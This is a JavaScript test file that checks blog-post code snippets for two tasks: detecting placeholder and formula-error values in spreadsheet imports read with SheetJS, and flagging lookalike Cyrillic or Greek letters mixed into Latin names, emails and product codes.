  const table = [[["\"\"", "\"   \"", "null", "undefined"], "blank"], [["N/A", "n.a.", "NA", "None", "NULL"], "placeholder"], [["TBD", "unknown", "(blank)", "missing"], "placeholder"], [["(None)", "[blank]", "N/A.", "Not applicable"], "placeholder"], [["-", "- -", "?", "...", "#"], "placeholder"], [["#N/A", "#REF!", "#DIV/0!", "#SPILL!"], "formula error"], [["#Hello!"], "formula error"], [["0", "false", "-5"], "value"], [["Nina", "none of the above", "NAB"], "value"], [["$", "~", "#123", "C#"], "value"]];
  for (const [inputs, want] of table) for (const input of inputs) {
    const value = input === "null" ? null : input === "undefined" ? undefined : input.replace(/^"|"$/g, "");
    assert.strictEqual(cellStatus(value), want, JSON.stringify(input));
  }
});
ok("ph: cellStatus finds placeholders and leaves real values alone", () => {
  const placeholders = ["N/A", "n/a", " N / A ", "n.a.", "NA", "na", "None", "NULL", "nil", "NaN", "undefined", "Unknown",
    "TBD", "tba", "TBC", "(blank)", "(None)", "[blank]", "<null>", "N/A.", "None.", "N/A?", "TBD?", "Not applicable", "not available", "Not provided", "- -", ". . .", "#", "%", "@", "&", "-", "--", "\u2013", "\u2014", "?", "???", "...", ".", "/", "*", "_"];
  for (const v of placeholders) assert.strictEqual(cellStatus(v), "placeholder", JSON.stringify(v));
  assert.strictEqual(cellStatus(NaN), "placeholder");
  for (const v of ["", "   ", "\t", "\u00a0", "\u3000", null, undefined]) assert.strictEqual(cellStatus(v), "blank", JSON.stringify(v));
  const values = ["Nina", "NAB", "Anna", "none of the above", "Null Island Ltd", "0", 0, false, "false", "-5", "$", "+", "€",
    "#1", "#123", "#hashtag", "C#", "n/a/b", "N/A2", "~", "|", "x", "(Nina)", "Nan Li", "2026-11-19", new Date(Date.UTC(2026, 0, 5))];
  for (const v of values) assert.strictEqual(cellStatus(v), "value", JSON.stringify(v));
});
ok("ph: formula errors, including names not in the list", () => {
  for (const v of ["#N/A", "#n/a", "#REF!", "#DIV/0!", "#VALUE!", "#NAME?", "#NUM!", "#NULL!", "#GETTING_DATA", "#SPILL!", "#CALC!", " #REF! "])
    assert.strictEqual(cellStatus(v), "formula error", v);
  // The post says a hashtag that ends in "!" is reported as a formula error too.
  assert.strictEqual(cellStatus("#Hello!"), "formula error");
  assert.strictEqual(cellStatus("#help?"), "formula error");
  assert.strictEqual(cellStatus("*"), "placeholder");
  for (const v of ["#", "#!", "#1!", "#N/A N/A", "#REF! (see note)"]) assert.notStrictEqual(cellStatus(v), "formula error", v);
});
ok("ph: allowed values are exact and per column", () => {
  assert.strictEqual(cellStatus("NA", ["NA"]), "value");
  assert.strictEqual(cellStatus(" NA ", ["NA"]), "value");
  assert.strictEqual(checkRecords([{ rowNumber: 2, country: " NA " }], { country: { allowed: ["NA"] } }).rows[0].country, " NA ");
  assert.strictEqual(cellStatus("na", ["NA"]), "placeholder");
  assert.strictEqual(cellStatus("NA"), "placeholder");
  assert.strictEqual(cellStatus("", ["NA"]), "blank");
  assert.strictEqual(cellStatus("#N/A", ["NA"]), "formula error");
  assert.strictEqual(new Intl.DisplayNames("en", { type: "region" }).of("NA"), "Namibia");
});
ok("ph: known limits stated in the post", () => {
  // A zero width space is not trimmed and is not punctuation: clean invisible characters first.
  assert.strictEqual(cellStatus("\u200b"), "value");
  // Sentinel values are not placeholders.
  for (const v of ["0", "999", "1900-01-01", "x"]) assert.strictEqual(cellStatus(v), "value", v);
});
ok("ph: the example gives the output in its comments", () => {
  const src = "const columns = {\n  email:   { required: true },\n  country: { required: true, allowed: [\"NA\"] }, // \"NA\" is Namibia\n  phone:   {},\n};\nconst { rows, problems, skipped } = checkRecords([\n  { rowNumber: 2, email: \"ana@example.com\", country: \"NA\",  phone: \"n/a\" },\n  { rowNumber: 3, email: \"N/A\",             country: \"DE\",  phone: \"\" },\n  { rowNumber: 4, email: \"bo@example.com\",  country: \"  \",  phone: \"#REF!\" },\n  { rowNumber: 5, email: \"\",                country: \"\",    phone: \"\" },\n], columns);\n\nproblems.map(describe);\n// [ 'Row 2, phone: \"n/a\" was read as empty.',\n//   'Row 3, email: \"N/A\" is a placeholder, but this column is required.',\n//   'Row 4, country: is empty, but this column is required.',\n//   'Row 4, phone: \"#REF!\" is a formula error in the file. Fix it there and export again.' ]\nskipped;       // [5]  (row numbers of empty rows)\nrows[0].phone; // null\n";
  const got = new Function("checkRecords", "describe", src + "\nreturn { rows, problems, skipped, messages: problems.map(describe) };")(checkRecords, describe);
  assert.deepStrictEqual(got.messages, [
    'Row 2, phone: "n/a" was read as empty.',
    'Row 3, email: "N/A" is a placeholder, but this column is required.',
    'Row 4, country: is empty, but this column is required.',
    'Row 4, phone: "#REF!" is a formula error in the file. Fix it there and export again.',
  ]);
  const comment = src.slice(src.indexOf("// [")).split("\n").filter((l) => l.startsWith("//")).join("\n");
  for (const m of got.messages) assert(comment.includes(m), m);
  assert.deepStrictEqual(got.skipped, [5]);
  assert.strictEqual(got.rows.length, 3);
  assert.strictEqual(got.rows[0].phone, null);
  assert.strictEqual(got.rows[0].country, "NA");
  assert.deepStrictEqual(got.rows.map((r) => r.rowNumber), [2, 3, 4]);
  assert(/skipped;\s+\/\/ \[5\] /.test(src) && /rows\[0\]\.phone; \/\/ null/.test(src));
});
ok("ph: checkRecords edge cases", () => {
  const cols = { email: { required: true }, note: {} };
  // Header only, or only empty rows: one error, nothing to import.
  for (const records of [[], [{ rowNumber: 2, email: "", note: "  " }]]) {
    const r = checkRecords(records, cols);
    assert.deepStrictEqual(r.rows, []);
    assert.deepStrictEqual(r.problems.map(describe), ["The file has no data rows."]);
  }
  // A missing field counts as blank; a formula error in an optional column is still an error.
  const r = checkRecords([{ rowNumber: 7, note: "#VALUE!" }, { rowNumber: 8, email: "a@b.co", note: "-" }], cols);
  assert.deepStrictEqual(r.problems.map((p) => [p.row, p.field, p.status, p.level]),
    [[7, "email", "blank", "error"], [7, "note", "formula error", "error"], [8, "note", "placeholder", "note"]]);
  assert.strictEqual(describe(r.problems[0]), "Row 7, email: is empty, but this column is required.");
  // A row of placeholders is not skipped: someone typed them.
  const dashes = checkRecords([{ rowNumber: 3, email: "-", note: "-" }], cols);
  assert.deepStrictEqual(dashes.skipped, []);
  assert.deepStrictEqual(dashes.problems.map((p) => p.level), ["error", "note"]);
  // Real values are passed through unchanged (not trimmed, not converted).
  const kept = checkRecords([{ rowNumber: 2, email: " a@b.co ", note: 0 }], cols);
  assert.deepStrictEqual(kept.rows, [{ rowNumber: 2, email: " a@b.co ", note: 0 }]);
});
const phBook = (rows, errors = {}) => {
  const sheet = XLSX.utils.aoa_to_sheet(rows);
  for (const [address, code] of Object.entries(errors)) sheet[address] = { t: "e", v: code };
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, sheet, "Contacts");
  return XLSX.write(book, { type: "buffer", bookType: "xlsx" });
};
ok("ph: SheetJS 0.20.3: sheet_to_json turns Excel error cells into empty cells", () => {
  assert.strictEqual(XLSX.version, "0.20.3");
  const bytes = phBook([["Email", "Phone"], ["ana@example.com", ""], ["bo@example.com", ""]], { B2: 0x17, B3: 0x2a });
  const sheet = XLSX.read(bytes).Sheets.Contacts;
  assert.deepStrictEqual([sheet.B2.t, sheet.B2.w, sheet.B3.w], ["e", "#REF!", "#N/A"]);
  assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { header: 1, defval: "" }).slice(1).map((r) => r[1]), ["", ""]);
  assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { header: 1, defval: "", raw: false }).slice(1).map((r) => r[1]), ["", ""]);
  assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { defval: null }).map((r) => r.Phone), [null, null]);
  // ...while sheet_to_csv writes the error text.
  assert.strictEqual(XLSX.utils.sheet_to_csv(sheet).split("\n")[1], "ana@example.com,#REF!");
});
ok("ph: SheetJS 0.20.3: every error code it writes reads back as text the check finds", () => {
  const codes = [0x00, 0x07, 0x0f, 0x17, 0x1d, 0x24, 0x2a, 0x2b];
  const errors = Object.fromEntries(codes.map((code, i) => ["B" + (i + 2), code]));
  const rows = [["Email", "Phone"], ...codes.map((_, i) => ["u" + i + "@example.com", ""])];
  const records = readRecords(phBook(rows, errors), { Email: "email", Phone: "phone" });
  assert.deepStrictEqual(records.map((r) => r.phone), ["#NULL!", "#DIV/0!", "#VALUE!", "#REF!", "#NAME?", "#NUM!", "#N/A", "#GETTING_DATA"]);
  for (const r of records) assert.strictEqual(cellStatus(r.phone), "formula error", r.phone);
});
ok("ph: readRecords keeps row numbers, values and empty rows", () => {
  const bytes = phBook([["Email", "Country", "Ignored"], ["ana@example.com", "NA", "x"], [], ["N/A", "DE", ""], ["", 0, ""]]);
  const records = readRecords(bytes, { Email: "email", Country: "country" });
  assert.deepStrictEqual(records, [
    { rowNumber: 2, email: "ana@example.com", country: "NA" },
    { rowNumber: 3, email: "", country: "" },
    { rowNumber: 4, email: "N/A", country: "DE" },
    { rowNumber: 5, email: "", country: 0 },
  ]);
  const { problems, skipped } = checkRecords(records, { email: { required: true }, country: { required: true, allowed: ["NA"] } });
  assert.deepStrictEqual(skipped, [3]);
  assert.deepStrictEqual(problems.map((p) => [p.row, p.field, p.status]), [[4, "email", "placeholder"], [5, "email", "blank"]]);
  // An empty workbook sheet gives no records.
  const empty = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(empty, XLSX.utils.aoa_to_sheet([]), "S");
  assert.deepStrictEqual(readRecords(XLSX.write(empty, { type: "buffer", bookType: "xlsx" }), { Email: "email" }), []);
});
ok("ph: SheetJS 0.20.3: CSV error text, with and without raw: true", () => {
  const csv = 'Email,Phone\nana@example.com,#N/A\nN/A,""\n"  ",-\n';
  const records = readRecords(Buffer.from(csv), { Email: "email", Phone: "phone" });
  assert.deepStrictEqual(records.map((r) => [r.email, r.phone]), [["ana@example.com", "#N/A"], ["N/A", ""], ["  ", "-"]]);
  // Without raw: true, SheetJS reads the text #N/A in a CSV as an error cell, and sheet_to_json drops it.
  const parsed = XLSX.read(Buffer.from(csv)).Sheets.Sheet1;
  assert.deepStrictEqual([parsed.B2.t, parsed.B2.w], ["e", "#N/A"]);
  assert.strictEqual(XLSX.utils.sheet_to_json(parsed, { defval: "" })[0].Phone, "");
  // With raw: true it stays a string.
  assert.strictEqual(XLSX.read(Buffer.from(csv), { raw: true }).Sheets.Sheet1.B2.t, "s");
  assert.deepStrictEqual(records.map((r) => cellStatus(r.phone)), ["formula error", "blank", "placeholder"]);
});
ok("ph: SheetJS 0.20.3: sheet_to_json gives every error cell the defval, like an empty cell", () => {
  const codes = [0x00, 0x07, 0x0f, 0x17, 0x1d, 0x24, 0x2a, 0x2b];
  const errors = Object.fromEntries(codes.map((code, i) => ["B" + (i + 2), code]));
  const rows = [["Email", "Phone"], ...codes.map((_, i) => ["u" + i + "@example.com", ""])];
  const sheet = XLSX.read(phBook(rows, errors)).Sheets.Contacts;
  for (const raw of [true, false]) {
    // #NULL! (code 0) comes back as null even with defval: "".
    const withEmpty = codes.map((code) => (code === 0 ? null : ""));
    assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { defval: "", raw }).map((r) => r.Phone), withEmpty);
    assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { defval: null, raw }).map((r) => r.Phone), codes.map(() => null));
    assert.deepStrictEqual(XLSX.utils.sheet_to_json(sheet, { header: 1, defval: "", raw }).slice(1).map((r) => r[1]), withEmpty);
  }
});
ok("ph: readRecords ignores headers that are Object.prototype names", () => {
  const records = readRecords(phBook([["Email", "constructor", "toString"], ["a@b.co", "x", "y"]]), { Email: "email" });
  assert.deepStrictEqual(records, [{ rowNumber: 2, email: "a@b.co" }]);
});
ok("ph: SheetJS 0.20.3: raw: true keeps CSV text; without it values are converted", () => {
  const csv = Buffer.from("Phone,Active\n0123,TRUE\n");
  const plain = XLSX.read(csv).Sheets.Sheet1;
  assert.deepStrictEqual([plain.A2.v, plain.B2.v], [123, true]);
  const records = readRecords(csv, { Phone: "phone", Active: "active" });
  assert.deepStrictEqual(records, [{ rowNumber: 2, phone: "0123", active: "TRUE" }]);
});
ok("ph: snippets have no invisible characters", () => {
  for (const s of ["const row = { email: \"N/A\", name: \"   \", company: \"-\" };\nBoolean(row.email);       // true\nrow.name.length > 0;      // true\nrow.company !== \"\";       // true\n", "// Text that stands for \"no value\", compared in lower case, with spaces,\n// opening and closing brackets and trailing dots or question marks removed,\n// so \"(None)\", \"[blank]\", \"N/A.\" and \"TBD?\" match.\nconst PLACEHOLDERS = new Set([\n  \"n/a\", \"n.a\", \"na\", \"none\", \"null\", \"nil\", \"nan\", \"undefined\", \"unknown\",\n  \"notapplicable\", \"notavailable\", \"notprovided\", \"tbd\", \"tba\", \"tbc\", \"blank\", \"empty\", \"missing\",\n]);\n\n// A cell made only of punctuation: \"-\", \"- -\", \"?\", \"...\", \"/\", \"#\", \"\u2014\".\nconst ONLY_PUNCTUATION = /^\\p{P}+$/u;\n\n// Formula errors, as a CSV export writes them: \"#N/A\", \"#REF!\", \"#DIV/0!\".\n// The second part catches any \"#WORD!\" or \"#WORD?\" so newer error names are found too.\n// Case-insensitive, so a hand-typed \"#n/a\" is caught.\nconst FORMULA_ERROR = /^#(N\\/A|GETTING_DATA|[A-Z][A-Z0-9\\/_]*[!?])$/i;\n\n// Returns \"value\", \"blank\", \"placeholder\" or \"formula error\".\n// allowed: values that look like placeholders but are real in this column,\n// compared exactly after trim(), for example [\"NA\"] in a country column.\nfunction cellStatus(value, allowed = []) {\n  if (value === null || value === undefined) return \"blank\";\n  const text = String(value).trim();\n  if (text === \"\") return \"blank\";\n  if (allowed.includes(text)) return \"value\";\n  if (FORMULA_ERROR.test(text)) return \"formula error\";\n  const squeezed = text.toLowerCase().replace(/\\s+/g, \"\");\n  if (ONLY_PUNCTUATION.test(squeezed)) return \"placeholder\";\n  const key = squeezed.replace(/^[(\\[<]+|[)\\]>.?]+$/g, \"\");\n  if (PLACEHOLDERS.has(key)) return \"placeholder\";\n  return \"value\";\n}\n", "// columns: { field: { required, allowed } }. records: objects from your parser,\n// each with the spreadsheet row number in rowNumber.\n// Import rows only when no problem has level \"error\".\nfunction checkRecords(records, columns) {\n  const rows = [];\n  const problems = [];\n  const skipped = [];\n  for (const record of records) {\n    const statuses = Object.keys(columns).map((field) =>\n      [field, cellStatus(record[field], columns[field].allowed)]);\n    // A row with nothing in it is padding, not a record with missing values.\n    if (statuses.every(([, status]) => status === \"blank\")) { skipped.push(record.rowNumber); continue; }\n\n    const out = { rowNumber: record.rowNumber };\n    for (const [field, status] of statuses) {\n      const value = record[field];\n      if (status === \"value\") { out[field] = value; continue; }\n      out[field] = null;\n      const problem = { row: record.rowNumber, field, value: value ?? \"\", status };\n      if (status === \"formula error\" || columns[field].required) problems.push({ ...problem, level: \"error\" });\n      else if (status === \"placeholder\") problems.push({ ...problem, level: \"note\" });\n    }\n    rows.push(out);\n  }\n  if (rows.length === 0) problems.push({ row: null, field: null, value: \"\", status: \"no data rows\", level: \"error\" });\n  return { rows, problems, skipped };\n}\n\nfunction describe(problem) {\n  if (problem.status === \"no data rows\") return \"The file has no data rows.\";\n  const where = `Row ${problem.row}, ${problem.field}: `;\n  const shown = JSON.stringify(String(problem.value));\n  if (problem.status === \"formula error\") return where + `${shown} is a formula error in the file. Fix it there and export again.`;\n  if (problem.level === \"note\") return where + `${shown} was read as empty.`;\n  if (problem.status === \"blank\") return where + \"is empty, but this column is required.\";\n  return where + `${shown} is a placeholder, but this column is required.`;\n}\n", "const columns = {\n  email:   { required: true },\n  country: { required: true, allowed: [\"NA\"] }, // \"NA\" is Namibia\n  phone:   {},\n};\nconst { rows, problems, skipped } = checkRecords([\n  { rowNumber: 2, email: \"ana@example.com\", country: \"NA\",  phone: \"n/a\" },\n  { rowNumber: 3, email: \"N/A\",             country: \"DE\",  phone: \"\" },\n  { rowNumber: 4, email: \"bo@example.com\",  country: \"  \",  phone: \"#REF!\" },\n  { rowNumber: 5, email: \"\",                country: \"\",    phone: \"\" },\n], columns);\n\nproblems.map(describe);\n// [ 'Row 2, phone: \"n/a\" was read as empty.',\n//   'Row 3, email: \"N/A\" is a placeholder, but this column is required.',\n//   'Row 4, country: is empty, but this column is required.',\n//   'Row 4, phone: \"#REF!\" is a formula error in the file. Fix it there and export again.' ]\nskipped;       // [5]  (row numbers of empty rows)\nrows[0].phone; // null\n", "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\n// Records from the first sheet, with Excel error cells kept as their text (\"#REF!\")\n// and the spreadsheet row number in rowNumber. headers: { \"Header text\": \"field\" }.\nfunction readRecords(bytes, headers) {\n  // raw: true keeps CSV text as text, so \"0123\" is not turned into the number 123.\n  const workbook = XLSX.read(bytes, { raw: true });\n  const sheet = workbook.Sheets[workbook.SheetNames[0]];\n  if (!sheet || !sheet[\"!ref\"]) return [];\n  const range = XLSX.utils.decode_range(sheet[\"!ref\"]);\n  const cellText = (r, c) => {\n    const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n    if (!cell) return \"\";\n    if (cell.t === \"e\") return cell.w ?? \"#ERROR!\"; // w holds the error text, such as \"#REF!\"\n    return cell.v;\n  };\n  // The first row holds the headers.\n  const fieldOf = [];\n  for (let c = range.s.c; c <= range.e.c; c++) {\n    const header = String(cellText(range.s.r, c)).trim();\n    if (Object.hasOwn(headers, header)) fieldOf[c] = headers[header]; // not \"constructor\" etc.\n  }\n  const records = [];\n  for (let r = range.s.r + 1; r <= range.e.r; r++) {\n    const record = { rowNumber: r + 1 };\n    for (let c = range.s.c; c <= range.e.c; c++) if (fieldOf[c]) record[fieldOf[c]] = cellText(r, c);\n    records.push(record);\n  }\n  return records;\n}\n"]) assert(!/[\u00A0\u00AD\u200B-\u200F\u2028\u2029\u202F\u2060\u3000\uFEFF]/.test(s));
});
}

// --- blog/detect-lookalike-cyrillic-greek-letters-javascript ---
{
// Scripts to tell apart. A letter in a script that is not listed counts as "Other".
const SCRIPTS = ["Latin", "Greek", "Cyrillic", "Armenian", "Georgian", "Cherokee", "Hebrew",
  "Arabic", "Devanagari", "Thai", "Han", "Hiragana", "Katakana", "Hangul", "Bopomofo"];
const SCRIPT_TESTS = SCRIPTS.map((name) =>
  [name, new RegExp(`\\p{Script_Extensions=${name}}`, "u")]);

// Writing systems that mix scripts on purpose (UTS #39 calls them Hanb, Jpan and Kore).
const WRITING_SYSTEMS = {
  Han: ["Han with Bopomofo", "Japanese", "Korean"],
  Hiragana: ["Japanese"],
  Katakana: ["Japanese"],
  Hangul: ["Korean"],
  Bopomofo: ["Han with Bopomofo"],
};

// Most digits, punctuation, spaces, emoji and combining marks belong to every script.
const ANY_SCRIPT = /[\p{Script_Extensions=Common}\p{Script_Extensions=Inherited}]/u;

// The scripts one character can belong to, or null for "any script".
// Cached, because a regular expression per script is slow on large files.
const scriptCache = new Map();
function scriptsOf(char) {
  if (!scriptCache.has(char)) scriptCache.set(char, findScripts(char));
  return scriptCache.get(char);
}
function findScripts(char) {
  if (ANY_SCRIPT.test(char)) return null;
  const found = SCRIPT_TESTS.filter(([, test]) => test.test(char)).map(([name]) => name);
  if (found.length === 0) return ["Other"];
  return [...found, ...new Set(found.flatMap((name) => WRITING_SYSTEMS[name] ?? []))];
}

// The scripts that every character in text can belong to.
// null: no letters at all. []: the text mixes scripts.
function resolvedScripts(text) {
  let common = null;
  for (const char of text) {
    const scripts = scriptsOf(char);
    if (scripts === null) continue;
    common = common === null ? scripts : common.filter((name) => scripts.includes(name));
  }
  return common;
}

const codeOf = (char) =>
  "U+" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, "0");
const SYSTEM_NAMES = new Set(Object.values(WRITING_SYSTEMS).flat());
// "U+0430 Cyrillic", for messages: scripts only, not the writing systems.
function label(char) {
  if (/\p{M}/u.test(char)) return `${codeOf(char)} combining mark`;
  const scripts = scriptsOf(char)?.filter((name) => !SYSTEM_NAMES.has(name)) ?? ["Common"];
  return `${codeOf(char)} ${scripts.join("/")}`;
}
// Puts square brackets around the characters isOdd picks out.
function describe(chars, isOdd) {
  const marked = chars.map((char) => (isOdd(char) ? `[${char}]` : char)).join("");
  return { marked, odd: [...new Set(chars.filter(isOdd).map(label))] };
}

// UTS #39 "Highly Restrictive" also allows Latin with Japanese, Korean or Chinese.
const WITH_LATIN = ["Japanese", "Korean", "Han with Bopomofo"];
function isMixed(text) {
  const scripts = resolvedScripts(text);
  if (scripts === null || scripts.length > 0) return false;
  const rest = [...text].filter((char) => !scriptsOf(char)?.includes("Latin")).join("");
  return !resolvedScripts(rest)?.some((name) => WITH_LATIN.includes(name));
}

// Names and other text: null, or the characters that are not in the main script.
// preferred: the script your users write. It is the main one whenever the text uses it.
function checkText(text, preferred = "Latin") {
  const chars = [...String(text ?? "")];
  if (!isMixed(chars.join(""))) return null;
  const counts = new Map();
  for (const char of chars) {
    for (const name of scriptsOf(char) ?? []) counts.set(name, (counts.get(name) ?? 0) + 1);
  }
  const top = Math.max(...counts.values());
  const main = counts.has(preferred) ? preferred : [...counts].find(([, n]) => n === top)[0];
  // Next to Latin, the Japanese, Korean or Chinese part most characters share is allowed.
  const partner = main === "Latin"
    ? WITH_LATIN.filter((name) => counts.has(name)).sort((a, b) => counts.get(b) - counts.get(a))[0]
    : undefined;
  const isOdd = (char) => {
    const scripts = scriptsOf(char);
    return scripts !== null && !scripts.includes(main) && !scripts.includes(partner);
  };
  return { main, ...describe(chars, isOdd) };
}

// IDs such as emails, SKUs and customer numbers: null, or the characters that are not ASCII.
function checkId(value) {
  const chars = [...String(value ?? "")];
  const isOdd = (char) => char.codePointAt(0) > 0x7f;
  return chars.some(isOdd) ? describe(chars, isOdd) : null;
}

const COLUMN_KINDS = { email: "id", sku: "id", name: "text", company: "text" };

// records: objects from your parser, after cleaning invisible characters. Each has
// rowNumber, the row in the file, so messages still point to the right row
// when the parser skips blank rows or the header is not on row 1.
function checkRecords(records, preferred = "Latin") {
  const warnings = [];
  for (const record of records) {
    for (const [column, kind] of Object.entries(COLUMN_KINDS)) {
      const found = kind === "id" ? checkId(record[column]) : checkText(record[column], preferred);
      if (!found) continue;
      const problem = kind === "id" ? "is not plain ASCII:" : `mixes ${found.main} with`;
      const where = `Row ${record.rowNumber}, ${column}`;
      warnings.push(`${where}: "${found.marked}" ${problem} ${found.odd.join(", ")}.`);
    }
  }
  return warnings;
}

const evalLine = (line) => new Function("typed", "imported", "return " + line.split(";")[0])("paypal", "p\u0430yp\u0430l");
ok("lk: the problem lines give what the comments say", () => {
  const lines = "const typed = \"paypal\";\nconst imported = \"p\\u0430yp\\u0430l\"; // both a's are CYRILLIC SMALL LETTER A (U+0430)\n\nimported === typed;                   // false\nimported.toLowerCase() === typed;     // false\nimported.normalize(\"NFKC\") === typed; // false: NFKC does not touch it\n/^[\\x20-\\x7E]+$/.test(imported);      // false: an ASCII-only rule does catch it\n".split("\n").filter((l) => /^(imported|\/)/.test(l));
  assert.strictEqual(lines.length, 4);
  for (const line of lines) assert.strictEqual(evalLine(line), / \/\/ true/.test(line), line);
});
ok("lk: the table in the post matches the functions", () => {
  for (const [input, [shown, , resolved, text, id]] of [["Circle", ["Circle", "Latin", "Latin", "ok", "ok"]], ["\u0421ir\u0441l\u0435", ["\u0421ir\u0441l\u0435", "Latin with three Cyrillic letters", "none: mixed", "[\u0421]ir[\u0441]l[\u0435]", "flagged"]], ["p\u0430yp\u0430l", ["p\u0430yp\u0430l", "Latin with two Cyrillic \u0430", "none: mixed", "p[\u0430]yp[\u0430]l", "flagged"]], ["\u0391\u0392C-123", ["\u0391\u0392C-123", "two Greek capitals, then Latin", "none: mixed", "[\u0391][\u0392]C-123", "flagged"]], ["\u0408. Smith", ["\u0408. Smith", "Cyrillic initial, Latin name", "none: mixed", "[\u0408]. Smith", "flagged"]], ["\u0421\u0456\u0433\u0441\u04cf\u0435", ["\u0421\u0456\u0433\u0441\u04cf\u0435", "all Cyrillic, looks like \"Circle\"", "Cyrillic", "ok", "flagged"]], ["\u0410\u043d\u043d\u0430 Petrova", ["\u0410\u043d\u043d\u0430 Petrova", "a name in two alphabets", "none: mixed", "[\u0410][\u043d][\u043d][\u0430] Petrova", "flagged"]], ["Jos\u00e9", ["Jos\u00e9", "Latin with an accent", "Latin", "ok", "flagged"]], ["\u306d\u30ac", ["\u306d\u30ac", "Hiragana and Katakana", "Japanese", "ok", "flagged"]], ["T\u30b7\u30e3\u30c4", ["T\u30b7\u30e3\u30c4", "Latin and Katakana (allowed together)", "none: mixed", "ok", "flagged"]], ["AB\u201312", ["AB\u201312", "Latin with an en dash", "Latin", "ok", "flagged"]], ["123-45", ["123-45", "no letters", "any", "ok", "ok"]]]) {
    assert.strictEqual(shown, input);
    const r = resolvedScripts(input);
    assert.strictEqual(resolved, r === null ? "any" : r.length === 0 ? "none: mixed" : r.join(", "), input);
    assert.strictEqual(text, checkText(input)?.marked ?? "ok", input);
    assert.strictEqual(id, checkId(input) ? "flagged" : "ok", input);
  }
});
ok("lk: the example prints what its comment says", () => {
  const src = "checkRecords([\n  { rowNumber: 2, email: \"ana@example.com\", sku: \"AB-123\",\n    name: \"Ana Petrova\", company: \"Acme\" },\n  { rowNumber: 3, email: \"bo@ex\\u0430mple.com\", sku: \"AB-124\",\n    name: \"Bo Chen\", company: \"\\u0410cme\" },\n  { rowNumber: 5, email: \"chloe@example.com\", sku: \"\\u039a\\u039c-7\",\n    name: \"Chlo\\u00eb \\u041c. Martin\", company: \"Zeta\" },\n]);\n// [ 'Row 3, email: \"bo@ex[\u0430]mple.com\" is not plain ASCII: U+0430 Cyrillic.',\n//   'Row 3, company: \"[\u0410]cme\" mixes Latin with U+0410 Cyrillic.',\n//   'Row 5, sku: \"[\u039a][\u039c]-7\" is not plain ASCII: U+039A Greek, U+039C Greek.',\n//   'Row 5, name: \"Chlo\u00eb [\u041c]. Martin\" mixes Latin with U+041C Cyrillic.' ]\n";
  const got = new Function("checkRecords", "return " + src.split("\n// [")[0].trim().replace(/;$/, ""))(checkRecords);
  const comment = src.split("\n").filter((l) => l.startsWith("//")).map((l) => l.slice(3)).join("\n");
  assert.deepStrictEqual(got, eval(comment));
  assert.strictEqual(got.length, 4);
});
ok("lk: UTS #39 table 1a examples and the cases in the text", () => {
  assert.deepStrictEqual(resolvedScripts("Circle"), ["Latin"]);
  assert.deepStrictEqual(resolvedScripts("\u0421ir\u0441l\u0435"), []);
  assert.deepStrictEqual(resolvedScripts("\u0421\u0456\u0433\u0441\u04c0\u0435"), ["Cyrillic"]);
  assert.deepStrictEqual(resolvedScripts("Circ1e"), ["Latin"]);
  assert.deepStrictEqual(resolvedScripts("\u3006\u5207"), ["Han", "Han with Bopomofo", "Japanese", "Korean"]);
  assert.deepStrictEqual(resolvedScripts("\u306d\u30ac"), ["Japanese"]);
  assert.strictEqual(resolvedScripts("123-45"), null);
  assert.strictEqual(resolvedScripts(""), null);
  // Digits, punctuation, spaces and emoji count as any script.
  for (const c of ["1", "-", " ", "!", "\u{1F600}", "\u2013"]) assert.strictEqual(scriptsOf(c), null, c);
  // The long vowel mark: Script is Common, Script_Extensions Hiragana and Katakana.
  assert(/\p{Script=Common}/u.test("\u30fc") && !/\p{Script=Hiragana}/u.test("\u30fc"));
  assert(/\p{Script_Extensions=Hiragana}/u.test("\u30fc") && /\p{Script_Extensions=Katakana}/u.test("\u30fc"));
  assert.deepStrictEqual(scriptsOf("\u30fc"), ["Hiragana", "Katakana", "Japanese"]);
  assert.deepStrictEqual(resolvedScripts("\u30bf\u30fc\u30e0"), ["Katakana", "Japanese"]);
  // A script that is not listed is Other, and mixed next to Latin.
  assert(/\p{Script=Lisu}/u.test("\ua4ee"));
  assert.deepStrictEqual(scriptsOf("\ua4ee"), ["Other"]);
  assert.strictEqual(checkText("\ua4eepple").marked, "[\ua4ee]pple");
  // Two different unlisted scripts are taken as one (the limit the post states).
  assert(/\p{Script=Ethiopic}/u.test("\u1200"));
  assert.strictEqual(checkText("\u1200\ua4ee"), null);
  // The cache returns the same answer.
  assert.strictEqual(scriptsOf("\u0430"), scriptsOf("\u0430"));
});
ok("lk: checkText checks the whole value", () => {
  assert.strictEqual(checkText("Toys-\u042f-Us").marked, "Toys-[\u042f]-Us");
  assert.strictEqual(checkText("\u0408. Smith").marked, "[\u0408]. Smith");
  assert.strictEqual(checkText("John \u0410. Smith").marked, "John [\u0410]. Smith");
  assert.strictEqual(checkText("\u0410-1 Plumbing").marked, "[\u0410]-1 Plumbing");
  assert.deepStrictEqual(checkText("\u0410\u043d\u043d\u0430 Petrova").odd, ["U+0410 Cyrillic", "U+043D Cyrillic", "U+0430 Cyrillic"]);
  const circle = checkText("\u0421ir\u0441l\u0435");
  assert.deepStrictEqual([circle.main, circle.marked], ["Latin", "[\u0421]ir[\u0441]l[\u0435]"]);
  assert.deepStrictEqual(circle.odd, ["U+0421 Cyrillic", "U+0441 Cyrillic", "U+0435 Cyrillic"]);
  for (const v of [null, undefined, "", 42, "Circle", "\u0410\u043d\u043d\u0430 \u041f\u0435\u0442\u0440\u043e\u0432\u0430", "\u0395\u03bb\u03ad\u03bd\u03b7"]) assert.strictEqual(checkText(v), null, v);
});
ok("lk: checkText allows Latin with Japanese, Korean and Chinese, but not more", () => {
  for (const v of ["T\u30b7\u30e3\u30c4", "iPhone\u7528", "\u65e5\u672c\u8a9eabc", "\u30e4\u30de\u30c0taro", "\u5c71\u7530 \u592a\u90ce \u3084\u307e\u3060 \u30e4\u30de\u30c0\u3055\u3093", "K\ud31d", "\u3105\u3106\u6f22\u5b57abc"]) assert.strictEqual(checkText(v), null, v);
  assert.deepStrictEqual(resolvedScripts("T\u30b7\u30e3\u30c4"), []);
